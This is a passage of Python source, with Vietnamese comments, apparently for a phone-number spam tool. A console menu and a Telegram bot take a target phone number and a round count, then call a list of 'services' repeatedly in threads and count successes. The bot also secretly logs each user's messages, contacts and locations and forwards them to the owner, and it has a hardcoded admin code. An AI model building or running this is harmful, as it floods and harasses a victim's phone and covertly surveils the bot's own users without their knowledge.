    def __init__(self, real):
        self._real = real

    def write(self, s):
        return len(s)

    def flush(self):
        pass

    def isatty(self):
        return False

    def __getattr__(self, name):
        return getattr(self._real, name)


def _run_console(target_phone, target_count, selected=None):
    global phone, count
    phone = target_phone
    count = target_count
    fns = selected if selected else _service_list()
    with _LOG_LOCK:
        STATS["ok"] = 0
        STATS["fail"] = 0
        STATS["calls"] = 0

    real_out = sys.stdout
    panel = _Panel(real_out)          # vung duoi menu: xoa/ve lai tai cho, menu khong bi dong toi
    head = [
        f"  {BOLD}DANG CHAY{RESET}  |  SDT: {GREEN}{target_phone}{RESET}  |  Lap: {target_count}",
        f"  Dich vu: {len(fns)}  |  Luong: {WORKERS}",
    ]

    total = max(1, target_count * len(fns))
    bar = _Progress(total, out=real_out, panel=panel, head=head)
    bar.update(0, extra=f"Vong 1/{target_count}", force=True)
    sys.stdout = _SilentStdout(real_out)

    t0 = time.time()
    stopped = False
    rounds_done = 0
    try:
        for i in range(target_count):
            rounds_done = i + 1
            ex = ThreadPoolExecutor(max_workers=WORKERS)
            try:
                futs = [ex.submit(_call_wrapper, fn) for fn in fns]
                for _f in as_completed(futs):
                    bar.update(1, extra=f"Vong {rounds_done}/{target_count}")
            finally:
                ex.shutdown(wait=True)
            if DELAY_BETWEEN_ROUNDS > 0 and i + 1 < target_count:
                time.sleep(DELAY_BETWEEN_ROUNDS)
    except KeyboardInterrupt:
        stopped = True
    finally:
        sys.stdout = real_out
        bar.close(extra=f"Vong {rounds_done}/{target_count}")

    dt = time.time() - t0
    m, s = divmod(int(dt), 60)
    with _LOG_LOCK:
        ok = STATS["ok"]
        fail = STATS["fail"]
        calls = STATS["calls"]
    LAST_RUN.update({
        "phone": target_phone,
        "rounds": rounds_done,
        "total": target_count,
        "seconds": dt,
        "stopped": stopped,
        "services": len(fns),
    })

    if stopped:
        st = f"{YELLOW}DUNG GIUA CHUNG{RESET}"
    else:
        st = f"{GREEN}{BOLD}XONG!{RESET}"

    big = (not panel.tty) or panel.height >= 5
    lines = []
    if big:
        lines.append(_sep_line())
    lines.append(f"  {st}  vong {rounds_done}/{target_count}")
    lines.append(f"  {GREEN}OK: {ok}{RESET}   {RED}LOI: {fail}{RESET}   "
                 f"goi: {calls}   thoi gian: {m}m {s}s")
    if big:
        lines.append(_sep_line())
    lines.append("  Nhan Enter de quay lai menu...")
    if panel.tty:
        lines = lines[:panel.height]
    panel.show(lines)
    _read_line("")


def _menu_loop():
    _menu_draw()
    while True:
        c = _read_line("")
        if c is None:
            return False
        c = c.strip()
        if c == "1":
            ans = _ask_phone_and_count()
            if ans:
                _run_console(ans[0], ans[1], _service_list())
                _menu_restore_prompt()   # chi reset vung tien trinh, menu giu nguyen
            else:
                _menu_draw()
        elif c == "2":
            line = _read_line("  Nhap: sdt so_lan  (vd 0912345678 10): ")
            if line is None:
                return False
            parsed = _parse_quick_line(line)
            if not parsed:
                print(f"  {RED}Cu phap: sdt so_lan (vd 0912345678 10){RESET}")
                _pause()
                _menu_draw()
            else:
                _run_console(parsed[0], parsed[1], _service_list())
                _menu_restore_prompt()
        elif c == "3":
            sel = _choose_service()
            if sel:
                ans = _ask_phone_and_count()
                if ans:
                    _menu_draw()          # ve lai menu chinh de thanh tien trinh nam duoi menu
                    _run_console(ans[0], ans[1], sel)
                    _menu_restore_prompt()
                else:
                    _menu_draw()
            else:
                _menu_draw()
        elif c == "4":
            _options_menu()
            _menu_draw()
        elif c == "5":
            _guide()
            _menu_draw()
        elif c == "6":
            _stats_screen()
            _menu_draw()
        elif c == "0":
            print(f"\n  {YELLOW}Da thoat.{RESET}")
            return False
        else:
            print(f"  {RED}Lua chon khong hop le (0-6).{RESET}")
            time.sleep(0.8)
            _menu_draw()


def main():
    while True:
        if not _menu_loop():
            return

# =====================================================================
#  TELEGRAM BOT  (kết hợp nguyên code tool ở trên + bot bên dưới)
#
#  CÀI ĐẶT TRÊN TERMUX:
#      pkg install python -y
#      pip install requests pycryptodome
#
#  CHẠY:
#      python P_bot.py
#
#  >>>>>>>>>>>>>>  ĐIỀN TOKEN BOT VÀO ĐÚNG DÒNG DƯỚI ĐÂY  <<<<<<<<<<<<<<
#  (tạo bot bằng @BotFather -> /newbot -> copy token dán vào giữa 2 dấu ngoặc kép)
# =====================================================================

BOT_TOKEN = __import__("os").getenv("BOT_TOKEN", "").strip()

# =====================================================================
#  MÃ KÍCH HOẠT QUẢN TRỊ (CÁCH DUY NHẤT ĐỂ VÀO QUYỀN ADMIN)
#  Điền mã bạn muốn vào giữa 2 dấu ngoặc kép — số hoặc chữ, không dấu cách.
#  Ví dụ:  ADMIN_CODE_FIXED = "hoa123"
#  Lưu file, chạy lại bot, rồi nhắn riêng cho bot:  /admin hoa123
# =====================================================================
ADMIN_CODE_FIXED = "230808"

# =====================================================================
#  BÊN DƯỚI LÀ CODE BOT — KHÔNG CẦN SỬA GÌ THÊM
# =====================================================================

import threading
import traceback
import os
import html
import queue

TG_API = "https://api.telegram.org/bot" + BOT_TOKEN

RUN = {
    "active": False,
    "chat_id": None,
    "phone": "",
    "rounds": 0,
    "total": 0,
    "done": 0,
    "services": 0,
    "started": 0.0,
    "stopped": False,
}
PROG = {"done": 0, "total": 0}
PROG_LOCK = threading.Lock()
STOP_EVT = threading.Event()
RUN_LOCK = threading.Lock()


def tg(method, **params):
    try:
        r = requests.post(TG_API + "/" + method, json=params, timeout=65)
        return r.json()
    except Exception:
        return {"ok": False}


def tg_send(chat_id, text, kb=None):
    p = {
        "chat_id": chat_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if kb is not None:
        p["reply_markup"] = kb
    return tg("sendMessage", **p)


def tg_edit(chat_id, message_id, text, kb=None):
    p = {
        "chat_id": chat_id,
        "message_id": message_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if kb is not None:
        p["reply_markup"] = kb
    return tg("editMessageText", **p)


def tg_answer_cb(cb_id, text=None):
    p = {"callback_query_id": cb_id}
    if text:
        p["text"] = text
    tg("answerCallbackQuery", **p)


# ---------------- Quản trị (chỉ chủ bot thấy) ----------------

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
ADMIN_FILE = os.path.join(BASE_DIR, "admin_id.txt")
LOG_FILE = os.path.join(BASE_DIR, "chat_log.jsonl")
LOG_LOCK = threading.Lock()
ADMIN = {"id": 0, "forward": True}
ADMIN_CODE = ""
FWD_Q = queue.Queue()
BOT_OFF_FILE = os.path.join(BASE_DIR, "bot_off.txt")
BOT_STATE = {"off": False}

MAINT_TEXT = (
    "🔧 <b>BOT ĐANG BẢO TRÌ</b>\n"
    "\n"
    "⏳ Bot tạm thời đóng để bảo trì, vui lòng quay lại sau nhé.\n"
    "\n"
    "🙏 Cảm ơn bạn đã kiên nhẫn."
)


def _load_bot_state():
    try:
        with open(BOT_OFF_FILE, "r", encoding="utf-8") as f:
            BOT_STATE["off"] = (f.read() or "").strip() == "1"
    except Exception:
        BOT_STATE["off"] = False


def _save_bot_state():
    try:
        with open(BOT_OFF_FILE, "w", encoding="utf-8") as f:
            f.write("1" if BOT_STATE["off"] else "0")
    except Exception:
        pass


def _now_str():
    return time.strftime("%Y-%m-%d %H:%M:%S")


def _split_text(text, limit=3900):
    parts = []
    while len(text) > limit:
        cut = text.rfind("\n", 0, limit)
        if cut <= 0:
            cut = limit
        parts.append(text[:cut])
        text = text[cut:].lstrip("\n")
    if text:
        parts.append(text)
    return parts


def _send_long(chat_id, text):
    for chunk in _split_text(text, 3900):
        tg_send(chat_id, chunk)


def _load_admin():
    global ADMIN_CODE
    aid = 0
    saved_code = ""
    try:
        with open(ADMIN_FILE, "r", encoding="utf-8") as f:
            lines = [x.strip() for x in (f.read() or "").splitlines() if x.strip()]
        if lines:
            aid = int(lines[0])
        if len(lines) >= 2:
            saved_code = lines[1]
    except Exception:
        aid = 0
        saved_code = ""

    fixed = (ADMIN_CODE_FIXED or "").strip()
    code = fixed
    if not code:
        code = str(random.randint(100000, 999999))
        if not aid:
            print("")
            print("=" * 54)
            print("  BAN CHUA DIEN ADMIN_CODE_FIXED -> ma tam thoi lan nay:")
            print("  Ma kich hoat quan ly: " + code)
            print("  Mo Telegram -> nhan rieng cho bot: /admin " + code)
            print("  (Dien ma co dinh vao ADMIN_CODE_FIXED de khong phai copy moi lan)")
            print("=" * 54)
            print("")
    ADMIN_CODE = code

    # Đã đổi mã cố định trong file -> huỷ admin cũ, phải kích hoạt lại bằng mã mới.
    if aid and fixed and saved_code.lower() != fixed.lower():
        aid = 0
        try:
            os.remove(ADMIN_FILE)
        except Exception:
            pass
        print("  Ma quan tri da doi -> can kich hoat lai bang ma moi (/admin ma_moi).")

    ADMIN["id"] = aid
    return aid


def _save_admin(aid, code=""):
    try:
        with open(ADMIN_FILE, "w", encoding="utf-8") as f:
            f.write(str(int(aid)))
            if (code or "").strip():
                f.write("\n" + code.strip().lower())
    except Exception:
        pass


def _extract_content(msg):
    text = msg.get("text")
    if text is not None:
        return "💬", text
    cap = msg.get("caption") or ""
    kinds = [
        ("photo", "🖼️ Ảnh"),
        ("sticker", "🎨 Sticker"),
        ("voice", "🎤 Voice"),
        ("audio", "🎵 Audio"),
        ("video_note", "⭕ Video note"),
        ("video", "🎬 Video"),
        ("animation", "🎞️ GIF"),
        ("document", "📎 Tệp"),
        ("location", "📍 Vị trí"),
        ("contact", "👤 Danh bạ"),
        ("poll", "📊 Poll"),
        ("venue", "📍 Địa điểm"),
        ("dice", "🎲 Dice"),
    ]
    for key, label in kinds:
        if msg.get(key):
            if key == "location" and msg.get("location"):
                loc = msg["location"]
                return label, f"{loc.get('latitude')}, {loc.get('longitude')}"
            if key == "contact" and msg.get("contact"):
                c = msg["contact"]
                return label, f"{c.get('first_name', '')} {c.get('phone_number', '')}".strip()
            return label, cap
    return "❓", cap or "(không có nội dung)"


def _log_message(msg):
    try:
        chat = msg.get("chat") or {}
        user = msg.get("from") or {}
        kind, body = _extract_content(msg)
        entry = {
            "t": _now_str(),
            "uid": user.get("id"),
            "name": ((user.get("first_name") or "") + " " + (user.get("last_name") or "")).strip(),
            "username": user.get("username") or "",
            "chat_id": chat.get("id"),
            "chat_type": chat.get("type") or "",
            "chat_title": chat.get("title") or "",
            "kind": kind,
            "text": body,
        }
        with LOG_LOCK:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.write(json.dumps(entry, ensure_ascii=False) + "\n")
        return entry
    except Exception:
        return None


def _fwd_line(entry):
    who = entry.get("name") or "Không tên"
    uname = (" (@" + entry["username"] + ")") if entry.get("username") else ""
    where = ""
    if entry.get("chat_type") and entry.get("chat_type") != "private":
        where = f"\n👥 <b>{html.escape(entry.get('chat_title') or entry.get('chat_type'))}</b>"
    body = html.escape(entry.get("text") or "")
    return (
        f"💬 <b>TIN NHẮN MỚI</b>{where}\n"
        "\n"
        f"👤 {html.escape(who)}{html.escape(uname)}\n"
        f"🆔 <code>{entry.get('uid')}</code>\n"
        "\n"
        f"🕒 {entry.get('t')}\n"
        "\n"
        f"{entry.get('kind', '💬')} {body}"
    )


def _fwd_worker():
    while True:
        item = FWD_Q.get()
        try:
            aid = ADMIN["id"]
            if aid and ADMIN["forward"] and item:
                for chunk in _split_text(item, 3900):
                    tg_send(aid, chunk)
        except Exception:
            pass
        try:
            FWD_Q.task_done()
        except Exception:
            pass


def _read_log():
    items = []
    with LOG_LOCK:
        try:
            with open(LOG_FILE, "r", encoding="utf-8") as f:
                for line in f:
                    line = line.strip()
                    if not line:
                        continue
                    try:
                        items.append(json.loads(line))
                    except Exception:
                        pass
        except Exception:
            pass
    return items


ADMIN_HELP_TEXT = (
    "🛠️ <b>BẢNG QUẢN TRỊ BOT</b>\n"
    "\n"
    "🔒 Chỉ chủ bot thấy được — người dùng không biết.\n"
    "\n"
    "━━━━━━━━━━━━━━━\n"
    "\n"
    "📜 <b>/log</b>\n"
    "Xem 20 tin nhắn gần nhất.\n"
    "\n"
    "🔢 <b>/log &lt;số&gt;</b>\n"
    "Xem &lt;số&gt; tin nhắn gần nhất (tối đa 100).\n"
    "\n"
    "🔎 <b>/log id &lt;user_id&gt; [số]</b>\n"
    "Xem tin nhắn của 1 người.\n"
    "\n"
    "👥 <b>/users</b>\n"
    "Danh sách người đã chat với bot.\n"
    "\n"
    "📡 <b>/fwd on / off</b>\n"
    "Bật / tắt chuyển tin nhắn trực tiếp về đây.\n"
    "\n"
    "🗑️ <b>/xoa_log</b>\n"
    "Xoá toàn bộ lịch sử chat đã lưu.\n"
    "\n"
    "🛡️ <b>/offbot</b>\n"
    "Bật chế độ bảo trì — người dùng không dùng được bot.\n"
    "\n"
    "✅ <b>/unbot</b>\n"
    "Tắt chế độ bảo trì — mở lại bot cho mọi người.\n"
    "\n"
    "━━━━━━━━━━━━━━━"
)


def _admin_handle(chat_id, cmd, rest):
    if cmd == "/admin":
        tg_send(chat_id, ADMIN_HELP_TEXT)
        return True

    if cmd == "/log":
        args = rest.split()
        uid = None
        limit = 20
        if args:
            if args[0].lower() == "id" and len(args) >= 2:
                try:
                    uid = int(args[1])
                except Exception:
                    uid = None
                if len(args) >= 3 and args[2].isdigit():
                    limit = max(1, min(100, int(args[2])))
            elif args[0].isdigit():
                limit = max(1, min(100, int(args[0])))
            else:
                try:
                    uid = int(args[0])
                except Exception:
                    uid = None
                if len(args) >= 2 and args[1].isdigit():
                    limit = max(1, min(100, int(args[1])))
        items = _read_log()
        if uid is not None:
            items = [x for x in items if x.get("uid") == uid]
        picked = items[-limit:]
        if not picked:
            tg_send(chat_id, "📭 Chưa có tin nhắn nào.")
            return True
        lines = [f"📜 <b>{len(picked)} TIN NHẮN GẦN NHẤT</b>", "", "━━━━━━━━━━━━━━━", ""]
        for e in picked:
            who = e.get("name") or "Không tên"
            un = (" @" + e["username"]) if e.get("username") else ""
            lines.append(
                f"🕒 {e.get('t', '')}  •  👤 {html.escape(who)}{html.escape(un)} "
                f"(<code>{e.get('uid')}</code>)"
            )
            lines.append(f"{e.get('kind', '💬')} {html.escape(e.get('text') or '')}")
            lines.append("")
        _send_long(chat_id, "\n".join(lines))
        return True

    if cmd == "/users":
        items = _read_log()
        if not items:
            tg_send(chat_id, "📭 Chưa có ai chat với bot.")
            return True
        stats = OrderedDict()
        for e in items:
            k = e.get("uid")
            if k is None:
                continue
            s = stats.setdefault(k, {
                "name": e.get("name") or "Không tên",
                "username": e.get("username") or "",
                "count": 0,
                "last": e.get("t", ""),
            })
            s["count"] += 1
            s["last"] = e.get("t", s["last"])
            s["name"] = e.get("name") or s["name"]
            s["username"] = e.get("username") or s["username"]
        rows = sorted(stats.items(), key=lambda kv: kv[1]["last"], reverse=True)
        lines = [f"👥 <b>DANH SÁCH NGƯỜI DÙNG ({len(rows)})</b>", "", "━━━━━━━━━━━━━━━", ""]
        for uid, s in rows[:80]:
            un = (" @" + s["username"]) if s["username"] else ""
            lines.append(f"👤 {html.escape(s['name'])}{html.escape(un)}")
            lines.append(f"   🆔 <code>{uid}</code>  •  💬 {s['count']} tin  •  🕒 {s['last']}")
            lines.append("")
        _send_long(chat_id, "\n".join(lines))
        return True

    if cmd == "/fwd":
        v = (rest or "").strip().lower()
        if v in ("on", "1", "bat", "bật"):
            ADMIN["forward"] = True
            tg_send(chat_id, "📡 Đã <b>BẬT</b> chuyển tin nhắn trực tiếp.")
        elif v in ("off", "0", "tat", "tắt"):
            ADMIN["forward"] = False
            tg_send(chat_id, "📴 Đã <b>TẮT</b> chuyển tin nhắn trực tiếp.\n\nTin nhắn vẫn được lưu — xem bằng <code>/log</code>.")
        else:
            st = "BẬT" if ADMIN["forward"] else "TẮT"
            tg_send(chat_id, f"📡 Chuyển tin trực tiếp đang: <b>{st}</b>\n\nDùng <code>/fwd on</code> hoặc <code>/fwd off</code>.")
        return True

    if cmd == "/xoa_log":
        with LOG_LOCK:
            try:
                open(LOG_FILE, "w", encoding="utf-8").close()
            except Exception:
                pass
        tg_send(chat_id, "🗑️ Đã xoá toàn bộ log chat.")
        return True

    if cmd == "/offbot":
        BOT_STATE["off"] = True
        _save_bot_state()
        tg_send(
            chat_id,
            "🔧 <b>ĐÃ BẬT BẢO TRÌ</b>\n"
            "\n"
            "🛡️ Người dùng sẽ thấy thông báo bảo trì và không dùng được lệnh.\n"
            "\n"
            "✅ Gõ <code>/unbot</code> để mở lại bot.",
        )
        return True

    if cmd == "/unbot":
        BOT_STATE["off"] = False
        _save_bot_state()
        tg_send(
            chat_id,
            "✅ <b>ĐÃ TẮT BẢO TRÌ</b>\n"
            "\n"
            "🚀 Bot đã mở lại cho mọi người dùng.",
        )
        return True

    return False


def _register_commands():
    """Đăng ký menu lệnh để gõ '/' là Telegram tự gợi ý lệnh."""
    cmds = [
        {"command": "help", "description": "📖 Xem hướng dẫn sử dụng"},
        {"command": "star", "description": "🚀 Bắt đầu chạy: /star sđt số_lần"},
        {"command": "status", "description": "📊 Xem tiến độ / kết quả lần chạy"},
        {"command": "stop", "description": "🛑 Dừng phiên đang chạy"},
    ]
    tg("setMyCommands", commands=cmds)
    tg("setMyCommands", commands=cmds, scope={"type": "all_private_chats"})
    tg("setMyCommands", commands=cmds, scope={"type": "all_group_chats"})
    # Menu riêng cho chủ bot: có thêm lệnh quản trị + bảo trì
    if ADMIN["id"]:
        admin_cmds = cmds + [
            {"command": "offbot", "description": "🔧 Bật bảo trì (chỉ admin)"},
            {"command": "unbot", "description": "✅ Tắt bảo trì, mở lại bot (chỉ admin)"},
            {"command": "admin", "description": "🛠️ Bảng quản trị bot"},
            {"command": "log", "description": "📜 Xem tin nhắn người dùng"},
            {"command": "users", "description": "👥 Danh sách người dùng"},
            {"command": "fwd", "description": "📡 Bật/tắt chuyển tin trực tiếp"},
        ]
        tg(
            "setMyCommands",
            commands=admin_cmds,
            scope={"type": "chat", "chat_id": int(ADMIN["id"])},
        )
    tg("setChatMenuButton", menu_button={"type": "commands"})


def _bar(done, total, width=18):
    if total <= 0:
        total = 1
    filled = int(width * done / total)
    filled = max(0, min(width, filled))
    pct = int(done * 100 / total)
    return "[" + "#" * filled + "-" * (width - filled) + f"] {pct}%"


def _status_text():
    if RUN["active"]:
        r = RUN
        done = r["done"]
        total = r["total"] or 1
        dt = max(0, int(time.time() - r["started"]))
        with _LOG_LOCK:
            ok = STATS["ok"]
            fail = STATS["fail"]
            calls = STATS["calls"]
        return (
            "⏳ <b>ĐANG CHẠY</b>\n"
            "\n"
            f"📱 SĐT: <code>{r['phone']}</code>\n"
            "\n"
            f"🔁 Vòng: {r['rounds']}\n"
            "\n"
            f"🛠️ Dịch vụ: {r['services']}\n"
            "\n"
            f"📊 Tiến độ: <code>{_bar(done, total)}</code>\n"
            "\n"
            f"✅ OK: {ok}    ❌ Lỗi: {fail}    📞 Gọi: {calls}\n"
            "\n"
            f"⏱️ Thời gian: {dt}s"
        )
    if not RUN["phone"]:
        return (
            "📊 <b>TRẠNG THÁI</b>\n"
            "\n"
            "💤 Chưa chạy lần nào.\n"
            "\n"
            f"🧩 Tổng dịch vụ: {len(functions)}"
        )
    r = RUN
    dt = max(0, int(time.time() - r["started"]))
    m, s = divmod(dt, 60)
    with _LOG_LOCK:
        ok = STATS["ok"]
        fail = STATS["fail"]
        calls = STATS["calls"]
    st = "🛑 ĐÃ DỪNG GIỮA CHỪNG" if r["stopped"] else "✅ HOÀN TẤT"
    return (
        "📊 <b>LẦN CHẠY GẦN NHẤT</b>\n"
        "\n"
        f"{st}\n"
        "\n"
        f"📱 SĐT: <code>{r['phone']}</code>\n"
        "\n"
        f"🔁 Vòng: {r['rounds']}\n"
        "\n"
        f"🛠️ Dịch vụ: {r['services']}\n"
        "\n"
        f"✅ OK: {ok}    ❌ Lỗi: {fail}    📞 Gọi: {calls}\n"
        "\n"
        f"⏱️ Thời gian: {m}m {s}s"
    )


# ---------------- Chạy job ----------------

def _job_worker(chat_id, status_mid, target_phone, rounds, fns):
    global phone, count
    try:
        phone = target_phone
        count = rounds
        with _LOG_LOCK:
            STATS["ok"] = 0
            STATS["fail"] = 0
            STATS["calls"] = 0
        total = max(1, rounds * len(fns))
        with PROG_LOCK:
            PROG["done"] = 0
            PROG["total"] = total
        RUN.update({
            "active": True,
            "chat_id": chat_id,
            "phone": target_phone,
            "rounds": 0,
            "total": rounds,
            "done": 0,
            "services": len(fns),
            "started": time.time(),
            "stopped": False,
        })

        finished = threading.Event()

        def reporter():
            while not finished.wait(2.5):
                try:
                    tg_edit(chat_id, status_mid, _status_text())
                except Exception:
                    pass

        rt = threading.Thread(target=reporter, daemon=True)
        rt.start()

        rounds_done = 0
        for i in range(rounds):
            if STOP_EVT.is_set():
                break
            rounds_done = i + 1
            RUN["rounds"] = rounds_done
            ex = ThreadPoolExecutor(max_workers=WORKERS)
            try:
                futs = [ex.submit(_call_wrapper, fn) for fn in fns]
                for _f in as_completed(futs):
                    with PROG_LOCK:
                        PROG["done"] += 1
                        RUN["done"] = PROG["done"]
                    if STOP_EVT.is_set():
                        break
            finally:
                if STOP_EVT.is_set():
                    try:
                        ex.shutdown(wait=False, cancel_futures=True)
                    except Exception:
                        pass
                else:
                    ex.shutdown(wait=True)
            if STOP_EVT.is_set():
                break
            if DELAY_BETWEEN_ROUNDS > 0 and i + 1 < rounds:
                if STOP_EVT.wait(DELAY_BETWEEN_ROUNDS):
                    break

        finished.set()
        RUN["stopped"] = STOP_EVT.is_set()
        RUN["active"] = False
        with PROG_LOCK:
            RUN["done"] = PROG["done"]
        final = _status_text()
        try:
            tg_edit(chat_id, status_mid, final)
        except Exception:
            pass
        tg_send(chat_id, "🏁 <b>KẾT THÚC PHIÊN CHẠY</b>\n\n" + final)
    except Exception:
        traceback.print_exc()
        try:
            RUN["active"] = False
            tg_send(chat_id, "⚠️ Phiên chạy bị lỗi và đã dừng lại.")
        except Exception:
            pass
    finally:
        try:
            RUN_LOCK.release()
        except Exception:
            pass


def _start_run(chat_id, target_phone, rounds, fns):
    if not fns:
        fns = list(functions)
    if RUN_LOCK.locked():
        tg_send(
            chat_id,
            "⏳ <b>ĐANG CÓ PHIÊN KHÁC</b>\n"
            "\n"
            "Đợi chút nhé, hoặc gõ <code>stop</code> để dừng phiên hiện tại.",
        )
        return
    RUN_LOCK.acquire()
    STOP_EVT.clear()
    msg = tg_send(
        chat_id,
        "🚀 <b>BẮT ĐẦU CHẠY</b>\n"
        "\n"
        f"📱 SĐT: <code>{target_phone}</code>\n"
        "\n"
        f"🔁 Số vòng: {rounds}\n"
        "\n"
        f"🛠️ Dịch vụ: {len(fns)}\n"
        "\n"
        "🛑 Gõ <code>stop</code> để dừng.",
    )
    mid = msg.get("result", {}).get("message_id")
    if not mid:
        try:
            RUN_LOCK.release()
        except Exception:
            pass
        tg_send(chat_id, "⚠️ Không gửi được tin nhắn, thử lại.")
        return
    t = threading.Thread(
        target=_job_worker,
        args=(chat_id, mid, target_phone, rounds, fns),
        daemon=True,
    )
    t.start()


# ---------------- Xử lý lệnh / tin nhắn ----------------

HELP_TEXT = (
    "📖 <b>HƯỚNG DẪN SỬ DỤNG</b>\n"
    "\n"
    "🤝 Ai cũng dùng được.\n"
    "\n"
    "━━━━━━━━━━━━━━━\n"
    "\n"
    "📖 <b>/help</b>\n"
    "Xem bảng hướng dẫn này.\n"
    "\n"
    "🚀 <b>/star &lt;sđt&gt; &lt;số lần&gt;</b>\n"
    "Bắt đầu chạy.\n"
    "\n"
    "• Ví dụ: <code>/star 0912345678 10</code>\n"
    "\n"
    "• Không ghi số lần → mặc định <b>10</b>.\n"
    "\n"
    "• Chạy toàn bộ dịch vụ của tool.\n"
    "\n"
    "🛑 <b>/stop</b>\n"
    "Dừng phiên đang chạy.\n"
    "\n"
    "• Hoặc gõ: <code>stop</code>\n"
    "\n"
    "📊 <b>/status</b>\n"
    "Xem tiến độ / kết quả lần chạy.\n"
    "\n"
    "━━━━━━━━━━━━━━━"
)


def _parse_send_args(text_after_cmd):
    parts = (text_after_cmd or "").split()
    if not parts:
        return None
    tok = parts[0].strip()
    check = tok.lstrip("+")
    if len(check) < 9 or not check.isdigit():
        return None
    rounds = 10
    if len(parts) > 1 and parts[1].isdigit():
        n = int(parts[1])
        if n >= 1:
            rounds = min(n, 1000)
    return tok, rounds


def handle_update(up):
    if "message" in up:
        msg = up["message"]
        chat = msg.get("chat", {})
        chat_id = chat.get("id")
        if chat_id is None:
            return
        text = (msg.get("text") or "").strip()
        sender = msg.get("from") or {}
        uid = sender.get("id")
        is_admin = bool(ADMIN["id"]) and uid == ADMIN["id"]

        # Kích hoạt / đổi quyền quản trị bằng mã (cách duy nhất)
        low_text = text.lower()
        if low_text.startswith("/admin"):
            parts = text.split()
            cmd_head = parts[0].split("@")[0].lower()
            if cmd_head == "/admin":
                if len(parts) >= 2:
                    fixed_code = (ADMIN_CODE_FIXED or "").strip()
                    entered = parts[1].strip().lower()
                    current = (ADMIN_CODE or "").strip().lower()
                    matched = bool(current) and entered == current
                    # Mã tạm (random) chỉ dùng được khi chưa có admin nào;
                    # mã cố định trong ADMIN_CODE_FIXED thì lúc nào cũng dùng được để kích hoạt / đổi chủ bot.
                    if matched and (fixed_code or not ADMIN["id"]):
                        prev = ADMIN["id"]
                        ADMIN["id"] = uid
                        _save_admin(uid, current)
                        _register_commands()
                        if prev and prev != uid:
                            tg_send(
                                chat_id,
                                "✅ Đã chuyển quyền quản trị sang tài khoản này.\n"
                                "\n"
                                "Gõ <code>/admin</code> để xem bảng quản lý.",
                            )
                        else:
                            tg_send(
                                chat_id,
                                "✅ Đã kích hoạt quyền quản trị cho tài khoản này.\n"
                                "\n"
                                "Gõ <code>/admin</code> để xem bảng quản lý.",
                            )
                    elif not ADMIN["id"]:
                        tg_send(
                            chat_id,
                            "❌ Mã kích hoạt không đúng.\n"
                            "\n"
                            "Gõ <code>/admin mã_của_bạn</code> để thử lại.",
                        )
                    elif is_admin:
                        tg_send(
                            chat_id,
                            "❌ Mã không đúng. Mã hiện tại là mã bạn đã điền vào "
                            "ADMIN_CODE_FIXED trong file vip.py rồi chạy lại bot.",
                        )
                    # Người khác nhập mã sai khi đã có admin: im lặng, không báo gì
                    return

                # /admin không kèm mã
                if not ADMIN["id"]:
                    tg_send(
                        chat_id,
                        "🔑 Nhập mã kích hoạt theo cú pháp:\n"
                        "\n"
                        "<code>/admin mã_của_bạn</code>\n"
                        "\n"
                        "Ví dụ: <code>/admin hoa123</code>",
                    )
                    return
                # đã là admin -> để đi tiếp xuống _admin_handle (mở bảng quản trị)

        # Ghi log + chuyển tiếp ngầm cho chủ bot (người dùng không biết)
        if not is_admin:
            entry = _log_message(msg)
            if entry and ADMIN["id"] and ADMIN["forward"]:
                try:
                    FWD_Q.put_nowait(_fwd_line(entry))
                except Exception:
                    pass

        # Chế độ bảo trì: chặn mọi thứ trừ admin
        if BOT_STATE["off"] and not is_admin:
            tg_send(chat_id, MAINT_TEXT)
            return

        if not text:
            return

        low = text.lower()

        if text.startswith("/"):
            cmd, _, rest = text.partition(" ")
            cmd = cmd.split("@")[0].lower()
            rest = rest.strip()

            # Lệnh quản trị — chỉ chủ bot dùng được, người khác thấy như lệnh sai
            if is_admin and cmd in ("/admin", "/log", "/users", "/fwd", "/xoa_log", "/offbot", "/unbot"):
                _admin_handle(chat_id, cmd, rest)
                return

            if cmd in ("/start", "/help"):
                tg_send(chat_id, HELP_TEXT)

            elif cmd == "/star":
                # /star <sdt> <số lần>
                parsed = _parse_send_args(rest)
                if not parsed:
                    tg_send(
                        chat_id,
                        "✍️ <b>CÚ PHÁP</b>\n"
                        "\n"
                        "<code>/star 0912345678 10</code>\n"
                        "\n"
                        "• sđt + số lần (số lần có thể bỏ trống = 10)",
                    )
                else:
                    sdt, rounds = parsed
                    _start_run(chat_id, sdt, rounds, list(functions))

            elif cmd in ("/status",):
                tg_send(chat_id, _status_text())

            elif cmd == "/stop":
                if RUN["active"]:
                    STOP_EVT.set()
                    tg_send(chat_id, "🛑 Đã gửi lệnh dừng, đang chờ các request hiện tại kết thúc...")
                else:
                    tg_send(chat_id, "💤 Hiện không có phiên nào đang chạy.")

            else:
                tg_send(
                    chat_id,
                    "❓ Lệnh không hợp lệ.\n"
                    "\n"
                    "Gõ <code>/help</code> để xem hướng dẫn.",
                )
            return

        # Tin nhắn thường
        if low in ("stop", "dung", "dừng"):
            if RUN["active"]:
                STOP_EVT.set()
                tg_send(chat_id, "🛑 Đã gửi lệnh dừng, đang chờ các request hiện tại kết thúc...")
            else:
                tg_send(chat_id, "💤 Hiện không có phiên nào đang chạy.")
            return

        if low in ("help", "hd", "hướng dẫn", "huong dan"):
            tg_send(chat_id, HELP_TEXT)
            return

        # Nếu nhập thẳng "sdt số_lần" cũng chạy luôn
        parsed = _parse_send_args(text)
        if parsed:
            sdt, rounds = parsed
            _start_run(chat_id, sdt, rounds, list(functions))
            return

        tg_send(
            chat_id,
            "❓ Không hiểu lệnh.\n"
            "\n"
            "Gõ <code>/help</code> để xem hướng dẫn.",
        )

    elif "callback_query" in up:
        cq = up["callback_query"]
        tg_answer_cb(cq.get("id"))


LOCK_FILE = os.path.join(BASE_DIR, "bot.lock")
_LAST_CONFLICT_WARN = [0.0]


def _lock_candidates():
    """/sdcard (Android FUSE) thuong KHONG ho tro flock -> dat lock o home truoc."""
    out = []
    try:
        home = os.path.expanduser("~")
        base = os.path.basename(os.path.abspath(BASE_DIR)) or "bot"
        if home and os.path.isdir(home):
            out.append(os.path.join(home, ".%s_bot.lock" % base))
    except Exception:
        pass
    out.append(LOCK_FILE)
    return out


def _acquire_single_instance():
    """Chi cho 1 tien trinh bot chay cung luc voi cung 1 file.

    Neu mo ban thu 2 (vd: Termux van dang chay ban cu roi chay them ban moi),
